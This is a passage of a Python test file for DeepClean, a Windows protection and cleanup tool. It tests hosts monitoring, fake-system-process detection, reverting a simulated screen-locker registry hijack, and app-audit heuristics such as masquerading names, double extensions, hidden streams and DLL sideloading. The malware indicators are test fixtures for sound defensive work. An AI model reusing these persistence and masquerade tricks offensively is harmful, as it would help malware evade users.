        # обычная правка пользователя НЕ откатывается (режим threat)
        with open(hp, "w", encoding="utf-8") as f:
            f.write(good + "10.1.1.1 myhost\n")
        r2 = mon.run_once()
        assert r2.get("action") is None, r2
        assert "myhost" in open(hp, "r", encoding="utf-8").read()
        mon.stop()


@test
def t_hosts_hard_protect_cycle():
    """Жёсткая защита hosts: включение/снятие, файл снова доступен."""
    import tempfile
    from core.hostsmonitor import HostsMonitor
    with tempfile.TemporaryDirectory(prefix="dc_hp_") as td:
        hp = _os.path.join(td, "hosts")
        with open(hp, "w", encoding="utf-8") as f:
            f.write("127.0.0.1 localhost\n")
        mon = HostsMonitor(hosts_path=hp, backup_dir=td, quarantine_dir=td)
        mon.protect_hard()    # ACL (Windows) + read-only — без исключений
        mon.unprotect()       # полный доступ обратно
        with open(hp, "a", encoding="utf-8") as f:
            f.write("# ok\n")


# ======================================================== csrssshield

@test
def t_csrss_fake_detection():
    """Чистая логика: фальшивые csrss/winlogon выявлены, легитимные — нет."""
    from core.csrssshield import analyze_processes
    root = r"C:\Windows" if _os.name == "nt" else "/windows"
    procs = [
        {"pid": 1, "name": "csrss.exe", "path": root + r"\System32\csrss.exe"},
        {"pid": 2, "name": "csrss.exe",
         "path": r"C:\Users\hacker\Desktop\csrss.exe"},
        {"pid": 3, "name": "smss.exe", "path": root + r"\System32\smss.exe"},
        {"pid": 4, "name": "winlogon.exe", "path": r"C:\Temp\winlogon.exe"},
        {"pid": 5, "name": "explorer.exe", "path": root + r"\explorer.exe"},
        {"pid": 6, "name": "explorer.exe",
         "path": r"C:\Users\x\AppData\Local\Temp\explorer.exe"},
    ]
    an = analyze_processes(procs, system_root=root)
    fakes = {p["pid"] for p in an["fake"]}
    oks = {p["pid"] for p in an["ok"]}
    assert fakes == {2, 4, 6}, an
    assert oks == {1, 3, 5}, an
    # путь неизвестен — НЕ считается фальшивым (нет ложных срабатываний)
    an2 = analyze_processes([{"pid": 9, "name": "csrss.exe", "path": ""}],
                             system_root=root)
    assert an2["unknown"] and not an2["fake"], an2


@test
def t_csrss_policy_revert_cycle():
    """Фейковый реестр: скан угонов + откат к безопасным значениям."""
    import tempfile
    from core.csrssshield import PolicyEngine
    reads = {}

    def reader(root, subkey, name):
        if (root, subkey, name) in reads:
            return True, reads[(root, subkey, name)], None
        return False, None, None

    def writer(root, subkey, name, value):
        reads[(root, subkey, name)] = value

    # винлокер включил блокировки и подменил Shell
    reads[("HKCU",
           r"Software\Microsoft\Windows\CurrentVersion\Policies\System",
           "DisableTaskMgr")] = 1
    reads[("HKCU",
           r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer",
           "NoDesktop")] = 1
    reads[("HKLM", r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon",
           "Shell")] = "C:\\Users\\x\\locker.exe"

    with tempfile.TemporaryDirectory(prefix="dc_pol_") as td:
        eng = PolicyEngine(reader=reader, writer=writer, backup_dir=td)
        findings = eng.scan()
        names = {f.rule.name for f in findings}
        assert "DisableTaskMgr" in names and "Shell" in names, findings
        assert not eng.errors, eng.errors
        fixed = eng.apply_defaults(findings, save_backup=True)
        assert len(fixed) >= 3, fixed
        # контрольный скан — чисто
        assert eng.scan() == [], eng.scan()
        # бэкап старых значений сохранён (возможен полный откат)
        backups = [f for f in _os.listdir(td) if f.endswith(".json")]
        assert backups, "бэкап политик не сохранён"


@test
def t_csrss_rescue_kit():
    """Аварийный набор: .reg + .cmd + чистый hosts создаются."""
    import tempfile
    from core.csrssshield import write_rescue_kit
    with tempfile.TemporaryDirectory(prefix="dc_resq_") as td:
        files = write_rescue_kit(td)
        assert len(files) >= 3, files
        for f in files:
            assert _os.path.exists(f) and _os.path.getsize(f) > 0, f


# ============================================================ sysguard

@test
def t_sysguard_resilient_loop():
    """Устойчивость: вечно падающий чек НЕ роняет стража, живой чек
    продолжает выполняться, ошибки учитываются в состоянии."""
    from core.sysguard import SystemGuard, GuardCheck

    class BoomCheck(GuardCheck):
        name = "boom"

        def run(self, ctx):
            raise RuntimeError("всегда плохо")

    class OkCheck(GuardCheck):
        name = "ok"

        def __init__(self):
            self.calls = 0

        def run(self, ctx):
            self.calls += 1
            return {"calls": self.calls}

    ok = OkCheck()
    g = SystemGuard(checks=[ok, BoomCheck()], interval=0.01)
    for _ in range(12):
        g.run_tick()           # ни один тик не должен бросать
    assert ok.calls >= 1, "живой чек перестал выполняться"
    st = g.state["boom"]
    assert st["fail"] >= 1 and st["ok"] is False, st
    assert g.state["ok"]["ok"] is True, g.state


@test
def t_sysguard_tick_report():
    """Отчёт тика: результаты чеков, счётчик тиков, пустые ошибки."""
    from core.sysguard import SystemGuard, GuardCheck

    class C(GuardCheck):
        name = "c"

        def run(self, ctx):
            return {"result": 42}

    g = SystemGuard(checks=[C()], interval=0.01)
    rep = g.run_tick()
    assert rep["checks"]["c"] == {"result": 42}, rep
    assert rep["errors"] == [], rep
    assert rep["tick"] == 1, rep

# ===== DeepClean 3.8.0: умный анализатор приложений / изоляция / удаление =====

@test
def t_peinfo_machine_synthetic():
    """peinfo.machine: битность синтетических PE (x86/x64/arm64) и не-PE."""
    import struct
    from core import peinfo

    def mkpe(machine):
        body = b'MZ' + b'\x00' * 58 + struct.pack('<I', 0x40)
        body += b'PE\x00\x00' + struct.pack('<H', machine) + b'\x00' * 64
        return body

    import tempfile
    import os as _os
    tmp = tempfile.mkdtemp(prefix='dc_pe_')
    try:
        cases = [(0x014c, 'x86'), (0x8664, 'x64'), (0xaa64, 'arm64'), (0x01c0, 'arm')]
        for code, want in cases:
            p = _os.path.join(tmp, f't_{want}.bin')
            with open(p, 'wb') as f:
                f.write(mkpe(code))
            assert peinfo.machine(p) == want, (want, peinfo.machine(p))
        junk = _os.path.join(tmp, 'junk.bin')
        with open(junk, 'wb') as f:
            f.write(b'not a pe file at all' * 8)
        assert peinfo.machine(junk) is None
        assert peinfo.is_pe(junk) is False
        assert peinfo.machine(_os.path.join(tmp, 'missing.exe')) is None
    finally:
        import shutil
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_peinfo_version_parse_synthetic():
    """peinfo.parse_version_info: свойства CompanyName/FileDescription."""
    import struct
    from core import peinfo

    def pad4(b):
        return b + b'\x00' * ((4 - len(b) % 4) % 4)

    def mkblock(key, value_bytes=b'', wtype=1, children=b''):
        wv = (len(value_bytes) // 2) if wtype else len(value_bytes)
        head = struct.pack('<HHH', 0, wv, wtype) + key.encode('utf-16-le') + b'\x00\x00'
        blob = pad4(head) + value_bytes + children
        blob += b'\x00' * ((4 - len(blob) % 4) % 4)
        total = len(blob)
        return struct.pack('<H', total) + blob[2:]

    def mkpair(k, v):
        val = v.encode('utf-16-le') + b'\x00\x00'
        return mkblock(k, val, 1)

    table = mkpair('CompanyName', 'Microsoft Corporation')
    table += mkpair('FileDescription', 'Fake System Utility')
    table += mkpair('OriginalFilename', 'csrss.exe')
    sfi = mkblock('StringFileInfo', b'', 1, mkblock('040904B0', b'', 1, table))
    root = mkblock('VS_VERSION_INFO', struct.pack('<I', 0xFEEF04BD) + b'\x00' * 48, 0, sfi)
    info = peinfo.parse_version_info(root)
    assert info.get('CompanyName') == 'Microsoft Corporation', info
    assert info.get('FileDescription') == 'Fake System Utility', info
    assert info.get('OriginalFilename') == 'csrss.exe', info
    assert peinfo.parse_version_info(b'\x00' * 32) == {}


@test
def t_bitness_platform_summary():
    """bitness: сводка разрядности без исключений, контракт reg_views."""
    from core import bitness

    s = bitness.summary()
    assert isinstance(s, dict)
    assert s['os_arch'] and isinstance(s['os_arch'], str)
    assert s['python_bits'] in (32, 64)
    views = bitness.reg_views()
    assert views in ([64, 32], [0]), views
    if __import__('os').name != 'nt':
        assert bitness.true_system32() == ''
        assert bitness.syswow64() == ''
        assert bitness.is_wow64() is None
        assert bitness.system_dirs() == []
    # PE-битность — через peinfo (не-PE → None)
    assert bitness.pe_bitness('/nonexistent/file.exe') is None


@test
def t_audit_masq_system_name():
    """appaudit: имя системного процесса вне системных каталогов — фактор."""
    from core import appaudit

    fake = appaudit.name_masq_factor(r'C:\Users\hacker\AppData\Local\Temp\csrss.exe',
                                     [r'C:\Windows\System32'])
    assert fake and fake[0][0] == 'masq_system_name', fake
    ok = appaudit.name_masq_factor(r'C:\Windows\System32\csrss.exe', [r'C:\Windows\System32'])
    assert ok == [], ok
    other = appaudit.name_masq_factor(r'C:\Apps\SuperTool\supertool.exe', [r'C:\Windows\System32'])
    assert other == [], other
    # нет системных каталогов для сравнения — фактор не выбрасывается вслепую
    silent = appaudit.name_masq_factor(r'D:\Tools\svchost.exe', [])
    assert silent and silent[0][0] == 'masq_system_name', silent


@test
def t_audit_fake_system_dir():
    """appaudit: каталог «System32» в профиле — маскировка под систему."""
    from core import appaudit

    fake = appaudit.fake_system_dir_factor(r'C:\Users\me\AppData\Local\System32',
                                           [r'C:\Windows\System32'])
    assert fake and fake[0][0] == 'fake_system_dir', fake
    real = appaudit.fake_system_dir_factor(r'C:\Windows\System32', [r'C:\Windows\System32'])
    assert real == [], real
    normal = appaudit.fake_system_dir_factor(r'C:\Program Files\Steam', [r'C:\Windows\System32'])
    assert normal == [], normal


@test
def t_audit_hidden_attrs():
    """appaudit: скрытый+системный атрибуты на исполнимом файле."""
    from core import appaudit

    both = appaudit.hidden_exec_factor(2 | 4)
    assert [c for c, _d in both] == ['hidden_exec'], both
    only_hidden = appaudit.hidden_exec_factor(2)
    assert [c for c, _d in only_hidden] == ['hidden_attr'], only_hidden
    assert appaudit.hidden_exec_factor(0) == []
    assert appaudit.hidden_exec_factor(None) == []
    assert appaudit.hidden_exec_factor(4) == []  # только системный — не прячет от глаз


@test
def t_audit_double_ext():
    """appaudit: двойные расширения (документ/медиа + исполнимый хвост)."""
    from core import appaudit

    for name in ('report.pdf.exe', 'photo(1).jpg.exe', 'movie.mp4.scr', 'архив.zip.js'):
        f = appaudit.double_ext_factor(name)
        assert f and f[0][0] == 'double_ext', (name, f)
    for name in ('report.pdf', 'supertool.exe', 'run.ps1', 'данные.xls'):
        assert appaudit.double_ext_factor(name) == [], name


@test
def t_audit_claim_fake_msft():
    """appaudit: свойства заявляют Microsoft — подписи Microsoft нет."""
    from core import appaudit

    vinfo = {'CompanyName': 'Microsoft Corporation', 'FileDescription': 'Windows System Process'}
    # не подписан вообще
    f = appaudit.claim_factor(vinfo, False, None)
    assert f and f[0][0] == 'msft_claim_fake', f
    # подписан кем-то другим
    f2 = appaudit.claim_factor(vinfo, True, 'Hacker Software Ltd')
    assert f2 and f2[0][0] == 'msft_claim_fake', f2
    # честный подписанный Microsoft — НЕ фактор (никаких ложных срабатываний)
    ok = appaudit.claim_factor(vinfo, True, 'Microsoft Windows')
    assert ok == [], ok
    # без свойств — не проверяется
    assert appaudit.claim_factor({}, False, None) == []
    # свойства не заявляют Microsoft
    assert appaudit.claim_factor({'CompanyName': 'Valve Corp.'}, False, None) == []


@test
def t_audit_score_thresholds():
    """appaudit: баллы 0-100 и пороги вердиктов (<35 чисто / 35-69 подозрительно / >=70 опасно)."""
    from core import appaudit

    assert appaudit.score([]) == (0, 'чисто')
    assert appaudit.score([('hidden_attr', '')]) == (8, 'чисто')
    s, v = appaudit.score([('double_ext', ''), ('no_signature', ''), ('persistence_run', '')])
    assert s == 31 and v == 'чисто', (s, v)
    s, v = appaudit.score([('double_ext', ''), ('no_signature', ''), ('persistence_run', ''),
                           ('hidden_attr', '')])
    assert s == 39 and v == 'подозрительно', (s, v)
    s, v = appaudit.score([('masq_system_name', ''), ('sys_service_user_bin', ''),
                           ('msft_claim_fake', '')])
    assert s >= 70 and v == 'опасно', (s, v)
    s, v = appaudit.score([(k, '') for k in appaudit.FACTOR_WEIGHTS])
    assert s == 100 and v == 'опасно'  # cap на 100
    # дедупликация факторов
    assert len(appaudit._dedupe([('a', 'x'), ('a', 'x'), ('b', 'y')])) == 2


@test
def t_audit_ads_factor():
    """appaudit: альтернативный поток NTFS с содержимым — фактор; Zone — шум."""
    from core import appaudit

    hit = appaudit.ads_factor([('Zone.Identifier', 1204), ('payload', 512)])
    assert hit and hit[0][0] == 'ads_payload', hit
    zone_only = appaudit.ads_factor([('Zone.Identifier', 1204)])
    assert zone_only == [], zone_only
    tiny = appaudit.ads_factor([('props', 4)])
    assert tiny == [], tiny
    assert appaudit.ads_factor([]) == []


@test
def t_audit_dll_sideload():
    """appaudit: системные DLL (version.dll и пр.) в каталоге приложения."""
    from core import appaudit

    hit = appaudit.dll_sideload_factor(['app.exe', 'version.dll', 'data.dat'])
    assert hit and hit[0][0] == 'dll_sideload', hit
    clean = appaudit.dll_sideload_factor(['app.exe', 'libeay32.dll', 'data.dat'])
    assert clean == [], clean
    assert appaudit.dll_sideload_factor([]) == []


@test
def t_audit_user_writable_segments():
    """appaudit: пользовательски-записываемые места (сегментная логика)."""
    from core import appaudit

    env = {'WINDIR': r'C:\Windows', 'PROGRAMFILES': r'C:\Program Files',
           'USERPROFILE': r'C:\Users\tester', 'PROGRAMDATA': r'C:\ProgramData'}
    assert appaudit._is_user_writable(r'C:\Users\tester\AppData\Local\MyApp\a.exe', env) is True
    assert appaudit._is_user_writable(r'C:\Users\tester\Downloads\tool.exe', env) is True
    assert appaudit._is_user_writable(r'C:\Windows\System32\svchost.exe', env) is False
    assert appaudit._is_user_writable(r'C:\Program Files\MyApp\app.exe', env) is False
    assert appaudit._is_user_writable(r'C:\ProgramData\MyApp\svc.exe', env) is True
    assert appaudit._is_user_writable('', env) is False
    assert appaudit._under(r'C:\Windows\System32\x\y.dll', [r'C:\Windows']) is True
    assert appaudit._under(r'D:\Other\x.dll', [r'C:\Windows']) is False


@test
def t_audit_app_root_grouping():
    """appaudit: группировка файлов по корневому каталогу приложения."""
    from core import appaudit

    roots = [r'C:\Program Files', r'C:\ProgramData']
    assert appaudit._app_root(r'C:\Program Files\MyApp\bin\tool.exe', roots) == r'C:\Program Files\MyApp'
    assert appaudit._app_root(r'C:\ProgramData\MyApp\svc.exe', roots) == r'C:\ProgramData\MyApp'
    # вне корней — родительский каталог
    assert appaudit._app_root(r'D:\Portable\App\run.exe', roots) == r'D:\Portable\App'
    assert appaudit._app_root('', roots) == ''


@test
def t_audit_matches_query():
    """appaudit: поиск конкретного приложения по имени (частичное совпадение)."""
    from core import appaudit

    assert appaudit._matches('Telegram Desktop', r'C:\Users\x\AppData\Local\TelegramDesktop', 'telegram')
    assert appaudit._matches('My Super Tool', r'C:\Program Files\MySuperTool', 'supertool')
    assert appaudit._matches('My Super Tool', r'C:\Program Files\MySuperTool', 'My Super Tool')
    assert not appaudit._matches('Steam', r'C:\Program Files\Steam', 'telegram')
    # запрос по пути
    assert appaudit._matches('Steam', r'C:\Program Files\Steam', r'C:\Program Files\Steam')


@test
def t_removal_guard_paths():
    """appremoval.guard_path: системные пути НЕНАРУШИМЫ, приложения — можно."""
    from core import appremoval

    env = {'WINDIR': r'C:\Windows', 'SYSTEMROOT': r'C:\Windows',
           'PROGRAMFILES': r'C:\Program Files',
           'PROGRAMFILES(X86)': r'C:\Program Files (x86)',
           'PROGRAMW6432': r'C:\Program Files',
           'COMMONPROGRAMFILES': r'C:\Program Files\Common Files',
           'COMMONPROGRAMFILES(X86)': r'C:\Program Files (x86)\Common Files',
           'PROGRAMDATA': r'C:\ProgramData', 'USERPROFILE': r'C:\Users\tester'}
    refused = [
        ('C:\\', 'корень диска'), ('D:\\', 'корень диска'),
        (r'C:\Windows', 'Windows целиком'), (r'C:\Windows\System32', 'System32'),
        (r'C:\Windows\System32\csrss.exe', 'файл системы'),
        (r'C:\Windows\WinSxS\amd64_microsoft.gdi_1.0.dll', 'WinSxS'),
        (r'C:\Program Files', 'Program Files сам'),
        (r'C:\Program Files\Microsoft', 'системный сегмент'),
        (r'C:\Program Files (x86)\Microsoft', 'системный сегмент x86'),
        (r'C:\Program Files\Common Files\System\ole.dll', 'common files'),
        (r'C:\ProgramData\Microsoft', 'ProgramData\\Microsoft'),
        (r'C:\ProgramData\Package Cache\{GUID}\x.msi', 'Package Cache'),
        (r'C:\Users', 'Users'), (r'C:\Users\tester', 'профиль сам'),
    ]
    for p, _note in refused:
        ok, why = appremoval.guard_path(p, env)
        assert ok is False, f'{p} должен быть ОТКЛОНЁН, получено: разрешено'
        assert why, f'{p}: нет причины отказа'
    allowed = [
        r'C:\Program Files\MyApp', r'C:\Program Files\MyApp\MyApp.exe',
        r'C:\Program Files (x86)\OldTool\uninstall.exe',
        r'C:\Users\tester\AppData\Local\MyApp', r'C:\Users\tester\AppData\Roaming\MyApp\cfg.ini',
        r'C:\ProgramData\MyApp\svc.exe', r'D:\Games\SomeGame\data.pak',
    ]
    for p in allowed:
        ok, why = appremoval.guard_path(p, env)
        assert ok is True, f'{p} должен быть РАЗРЕШЁН, причина отказа: {why}'


@test
def t_removal_guard_registry():
    """appremoval.guard_registry: системные ветки реестра НЕНАРУШИМЫ."""
    from core import appremoval

    refused = [
        'HKLM\\SOFTWARE', 'HKCU\\Software', 'HKCR',
        'HKLM\\SOFTWARE\\Microsoft', 'HKCU\\Software\\Microsoft',
        'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run',
        'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion',
        'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall',
        'HKCU\\Software\\Classes\\CLSID',
        'HKLM\\SOFTWARE\\Classes\\CLSID\\{12345678-1234-1234-1234-123456789012}\\InprocServer32',
        'HKLM\\SYSTEM\\CurrentControlSet\\Services', 'BADROOT\\x',
    ]
    for k in refused:
        ok, why = appremoval.guard_registry(k)
        assert ok is False, f'{k} должен быть ОТКЛОНЁН'
    allowed = [
        'HKLM\\SOFTWARE\\MyApp',
        'HKCU\\Software\\MyVendor\\MyApp',
        'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\{11111111-2222-3333-4444-555555555555}',
        'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\myapp.exe',
        'HKCU\\Software\\Classes\\CLSID\\{12345678-1234-1234-1234-123456789012}',
        'HKLM\\SOFTWARE\\Classes\\CLSID\\{87654321-4321-4321-4321-210987654321}',
    ]
    for k in allowed:
        ok, why = appremoval.guard_registry(k)
        assert ok is True, f'{k} должен быть РАЗРЕШЁН: {why}'


@test
def t_removal_map_and_plan_dry():
    """appremoval: карта по явным корням + план (карантин exe, удаление каталога)."""
    import os
    import tempfile
    from core import appremoval

    tmp = tempfile.mkdtemp(prefix='dc_rm_')
    try:
        app_dir = os.path.join(tmp, 'MySuperApp')
        os.makedirs(os.path.join(app_dir, 'bin'), exist_ok=True)
        os.makedirs(os.path.join(app_dir, 'data'), exist_ok=True)
        exe = os.path.join(app_dir, 'bin', 'app.exe')
        dll = os.path.join(app_dir, 'bin', 'lib.dll')
        dat = os.path.join(app_dir, 'data', 'db.dat')
        for p in (exe, dll, dat):
            with open(p, 'wb') as f:
                f.write(b'X' * 128)
        m = appremoval.map_app(None, 'MySuperApp', roots=[app_dir])
        assert m['name'] and m['roots'] and m['roots'][0] == app_dir, m['roots']
        assert len(m['files']) == 3, m['files']
        assert m['size'] == 3 * 128, m['size']
        findings = appremoval.plan_removal(m, None)
        quarantined = [f for f in findings if f.action == 'quarantine']
        dirs = [f for f in findings if f.action == 'delete' and f.kind == 'dir']
        assert len(quarantined) == 2, [f.target for f in quarantined]
        assert {os.path.basename(f.target) for f in quarantined} == {'app.exe', 'lib.dll'}
        assert len(dirs) == 1 and dirs[0].target == app_dir, dirs
        # файл данных не в карантине — удаляется вместе с каталогом
        assert not any(f.target == dat and f.action == 'quarantine' for f in findings)
        assert m['guarded'] == [], m['guarded']
    finally:
        import shutil
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_removal_plan_order():
    """appremoval.plan_removal: строгий порядок (процессы → службы → задачи → реестр → файлы)."""
    from core import appremoval

    m = {
        'name': 'SynthApp', 'roots': [r'C:\X\SynthApp'],
        'processes': [{'pid': 123, 'name': 'synth.exe', 'exe': r'C:\X\SynthApp\synth.exe'}],
        'services': [{'name': 'SynthSvc', 'bin': r'C:\X\SynthApp\svc.exe', 'pid': 0}],
        'tasks': ['\\SynthApp\\Updater'],
        'autoruns': [{'key': r'HKCU\Software\Microsoft\Windows\CurrentVersion\Run',
                     'name': 'SynthApp', 'wow64': 0}],
        'com': [{'key': r'HKCU\Software\Classes\CLSID\{12345678-1234-1234-1234-123456789012}',
                 'server': r'C:\X\SynthApp\com.dll', 'sub': 'InprocServer32'}],
        'apppaths': [{'key': r'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\synth.exe',
                      'wow64': 0}],
        'shortcuts': [],
        'files': [(r'C:\X\SynthApp\synth.exe', 10), (r'C:\X\SynthApp\com.dll', 6)],
        'uninstall': [{'key': r'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\{G}',
                       'wow64': 0}],
        'software_keys': [{'key': r'HKCU\Software\SynthVendor', 'wow64': 0}],
        'firewall': ['SynthRule'],
    }
    findings = appremoval.plan_removal(m, None)
    actions = [f.action for f in findings]
    assert actions[0] == 'process', actions
    assert actions[:4] == ['process', 'service_stop', 'service_disable', 'service_delete'], actions
    assert 'task' in actions and 'delete' in actions
    # автозапуск — значение реестра до файлов
    i_reg_value = actions.index('delete')
    assert findings[i_reg_value].kind == 'reg_value', findings[i_reg_value]
    # карантин exe/dll и удаление каталога
    quarantined = [f for f in findings if f.action == 'quarantine']
    assert {f.target for f in quarantined} == {r'C:\X\SynthApp\synth.exe', r'C:\X\SynthApp\com.dll'}
    dirs = [f for f in findings if f.kind == 'dir' and f.action == 'delete']
    assert len(dirs) == 1 and dirs[0].target == r'C:\X\SynthApp'
    # COM-ключ с GUID-листом прошёл защиту реестра
    assert any(f.kind == 'reg_key' and 'CLSID' in f.target for f in findings)
    # ветка Uninstall приложения в плане
    assert any('Uninstall\\{G}' in f.target for f in findings)


@test
def t_removal_execute_dry_no_changes():
    """appremoval.execute_removal: dry-run ничего не удаляет на диске."""
    import os
    import tempfile
    from core import appremoval

    tmp = tempfile.mkdtemp(prefix='dc_dry_')
    try:
        app_dir = os.path.join(tmp, 'DryApp')
        os.makedirs(app_dir, exist_ok=True)
        exe = os.path.join(app_dir, 'dry.exe')
        with open(exe, 'wb') as f:
            f.write(b'DRY' * 100)
        m = appremoval.map_app(None, 'DryApp', roots=[app_dir])
        findings = appremoval.plan_removal(m, None)
        assert findings
        app = make_app(tmp, dry=True)
        summary = appremoval.execute_removal(app, findings)
        assert summary['done'] == len(findings), summary
        assert summary['freed'] == 0 and summary['quarantined'] == 0, summary
        assert os.path.isfile(exe), 'dry-run удалил файл — НАРУШЕНИЕ'
    finally:
        import shutil
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_isolation_nonnt_contracts():
    """appisolation: контракты изоляции — вне Windows и на Windows (герметично).

    Вне Windows isolate честно говорит «недоступно», снятие пустое. На
    Windows (v3.8.1 — вместо SKIP) выполняется герметичный цикл: файрвол
    подменён счётчиком вызовов (никаких netsh), ACL — на временном файле
    (обратимо), процессов и служб в карте нет. Проверяется полный цикл
    isolate → isolated_list → release без изменения живой системы.
    """
    import os as _os
    from core import appisolation

    if _os.name != 'nt':
        m = {'name': 'XApp', 'roots': [], 'processes': [], 'services': [], 'files': []}
        summary = appisolation.isolate(None, m)
        assert summary['skipped'] and 'Windows' in summary['skipped'][0], summary
        assert appisolation.isolated_list() == []
        rel = appisolation.release(None, m)
        assert rel['resumed'] == [] and rel['fw_removed'] == 0, rel
    else:
        import shutil
        import tempfile
        tmp = tempfile.mkdtemp(prefix='dc_iso_')
        try:
            app = make_app(tmp)  # admin=False: шаг файрвола честно пропускается
            app_dir = os.path.join(tmp, 'XApp')
            os.makedirs(app_dir, exist_ok=True)
            exe = os.path.join(app_dir, 'xapp.exe')
            with open(exe, 'wb') as f:
                f.write(b'MZ' + b'\x00' * 64)
            m = {'name': 'XApp', 'roots': [app_dir], 'processes': [], 'services': [],
                 'files': [(exe, 100)], 'autoruns': []}
            fw_calls = []
            orig_add, orig_del = appisolation._fw_add, appisolation._fw_del
            appisolation._fw_add = lambda name, exe_: fw_calls.append(('add', name)) or True
            appisolation._fw_del = lambda name: fw_calls.append(('del', name)) or 2
            try:
                # v3.8.5: подмена живёт ВЕСЬ цикл isolate → release. Раньше
                # finally снимал её сразу после isolate(), снятие изоляции
                # шло в настоящий netsh (правил с именами DeepClean-Isolate-*
                # нет — 0 удалений), и на реальной Windows тест падал на
                # ровном месте: fw_removed == 0 вместо 2.
                summary = appisolation.isolate(app, m)
                assert summary['suspended'] == []
                assert any('администратор' in s for s in summary['skipped']), summary['skipped']
                assert len(summary['acl']) <= 1, summary['acl']  # DACL на своём файле
                iso = appisolation.isolated_list()
                assert iso and iso[0]['name'] == 'XApp', iso
                rel = appisolation.release(app, m)
            finally:
                appisolation._fw_add, appisolation._fw_del = orig_add, orig_del
            assert fw_calls == [('del', 'XApp')], fw_calls  # снятие — через счётчик, без netsh
            assert rel['resumed'] == [] and rel['fw_removed'] == 2, rel
            assert rel['acl_restored'] == [p for p in summary['acl']], rel
            assert appisolation.isolated_list() == []
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


@test
def t_isolation_startup_tokens():
    """appisolation: формат отключения StartupApproved и имена правил файрвола."""
    import os as _os
    from core import appisolation

    assert appisolation._DISABLED_VALUE == b'\x03\x00\x00\x00' + b'\x00' * 8
    assert appisolation._FW_NAME.format(tag='XApp') == 'DeepClean-Isolate-XApp'
    if _os.name != 'nt':
        assert appisolation.startup_disable('AnyApp') is None
        assert appisolation.startup_restore({'key': 'k', 'name': 'x', 'old': None, 'existed': False}) is False
    else:
        # токены формата реестра: имя правила + отключённое значение — только формат
        assert len(appisolation._DISABLED_VALUE) == 12


@test
def t_acl_nonnt_contract():
    """acl: контракты deny-execute — вне Windows и на Windows (без SKIP).

    Вне Windows все функции безопасно None/False. На Windows — обратимый
    цикл deny/has/restore на собственном временном файле (владельцу файла
    права на DACL не требуются); если окружение всё же не даёт менять DACL,
    проверяется честный контракт отказа: None/False без исключений —
    но БЕЗ пропуска теста (v3.8.1).
    """
    import os as _os
    from core import acl

    if _os.name != 'nt':
        assert acl.deny_execute('/tmp/whatever.exe') is None
        assert acl.restore_execute({'path': '/tmp/whatever.exe', 'old': None}) is False
        assert acl.has_deny_execute('/tmp/whatever.exe') is None
        assert acl.restore_execute(None) is False
        assert acl.deny_execute(42) is None
    else:
        import tempfile
        tmp = tempfile.mkdtemp(prefix='dc_acl_')
        try:
            p = tmp + '\\t.exe'
            with open(p, 'wb') as f:
                f.write(b'MZ' + b'\x00' * 64)
            tok = acl.deny_execute(p)
            if tok is None:
                # нет прав на DACL: честный контракт отказа без пропуска
                assert acl.has_deny_execute(p) in (True, False, None)
                assert acl.restore_execute({'path': p, 'old': None}) is False
            else:
                assert acl.has_deny_execute(p) is True
                assert acl.restore_execute(tok) is True
                assert acl.has_deny_execute(p) is False
            assert acl.restore_execute(None) is False
            assert acl.deny_execute(42) is None
        finally:
            import shutil
            shutil.rmtree(tmp, ignore_errors=True)


@test
def t_M89_registered_and_scan():
    """M89 в реестре модулей: уровень 2, вызов скана возвращает список."""
    from modules import MODULES, get_mod
    from modules import appaudit as m_appaudit

    assert len(MODULES) >= 89
    m89 = get_mod('M89')
    assert m89 is not None and m89['level'] == 2 and m89['admin'] is False
    assert m89['scan'] is m_appaudit.scan_appaudit
    ids = [m['id'] for m in MODULES]
    assert len(ids) == len(set(ids)), 'дубли ID модулей'
    import tempfile
    import os as _os
    tmp = tempfile.mkdtemp(prefix='dc_m89_')
    try:
        app = make_app(tmp)
        # v3.8.1: аудит живой системы на Windows подменён герметичной
        # _fake_system (реестр/процессы/задачи/сеть) — раньше на NT ушёл бы
        # в живой аудит всех установленных приложений (минуты).
        with _fake_system(app):
            findings = m_appaudit.scan_appaudit(app)
        assert isinstance(findings, list)
        if _os.name != 'nt':
            # вне Windows живой аудит пуст — все факторы только по NT-источникам
            assert findings == [], findings
    finally:
        import shutil
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_cli_app_flags():
    """CLI 3.8.0: флаги --app-audit/--app-remove/--app-isolate/--app-release."""
    import DeepClean as DC

    a = DC.build_parser().parse_args([])
    assert a.app_audit is None and a.app_remove is None
    assert a.app_isolate is None and a.app_release is None
    a2 = DC.build_parser().parse_args(['--app-audit'])
    assert a2.app_audit == '*', a2.app_audit
    a3 = DC.build_parser().parse_args(['--app-audit', 'Telegram'])
    assert a3.app_audit == 'Telegram'
    a4 = DC.build_parser().parse_args(['--app-remove', 'MyApp'])
    assert a4.app_remove == 'MyApp' and a4.app_isolate is None
    a5 = DC.build_parser().parse_args(['--app-isolate', 'MyApp'])
    assert a5.app_isolate == 'MyApp'
    a6 = DC.build_parser().parse_args(['--app-release', 'MyApp', '--dry-run'])
    assert a6.app_release == 'MyApp' and a6.dry_run is True
    # сочетание с общими флагами остаётся валидным
    DC.build_parser().parse_args(['--app-remove', 'MyApp', '--yes', '--out', 'r.json'])


@test
def t_version_3812():
    """Версия в константе и заголовке программы (пин обновляется релизом)."""
    from core.consts import VERSION

    assert VERSION == '3.8.16', VERSION
    import DeepClean as DC
    doc = DC.__doc__ or ''
    assert '3.8.12' in doc, 'в docstring DeepClean нет 3.8.12'
    assert 'герметичная анти-виртуализация' in doc and 'key_exists' in doc, \
        'в docstring DeepClean нет описания новинок 3.8.12'


@test
def t_fstring_py310_compat():
    """Весь проект не содержит конструкций, нелегальных в Python 3.10.

    Регрессия v3.8.2: f-string в core/appaudit.py содержал обратный слэш
    внутри {...}-выражения. Python 3.12+ (PEP 701) такое компилирует —
